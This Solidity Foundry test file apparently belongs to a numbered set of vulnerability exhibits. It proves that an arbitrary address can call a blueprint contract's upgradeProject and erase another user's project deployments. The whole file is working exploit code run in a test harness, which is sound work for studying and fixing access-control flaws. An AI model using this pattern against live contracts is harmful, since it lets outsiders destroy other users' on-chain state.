// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_348_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = vm.addr(0xA11CE);
        address attacker = address(0xA77);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        bytes32 pid = keccak256("L09-project");
        string memory proposal = "base64proposal";
        string memory url = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(address(0xBEEF));
        blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig);

        (, bytes32 proposalIDBefore, bytes32[] memory depIDsBefore) = blueprint.getProjectInfo(pid);
        assertEq(proposalIDBefore, bytes32(0));
        assertEq(depIDsBefore.length, 1);

        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        vm.prank(attacker);
        bool ok = _bypass("anyoneUpgradesProject", address(blueprint), data);
        assertTrue(ok, "upgradeProject bypass failed");

        (, bytes32 proposalIDAfter, bytes32[] memory depIDsAfter) = blueprint.getProjectInfo(pid);
        assertEq(proposalIDAfter, bytes32(0));
        assertEq(depIDsAfter.length, 0, "project state not reset");
    }
}
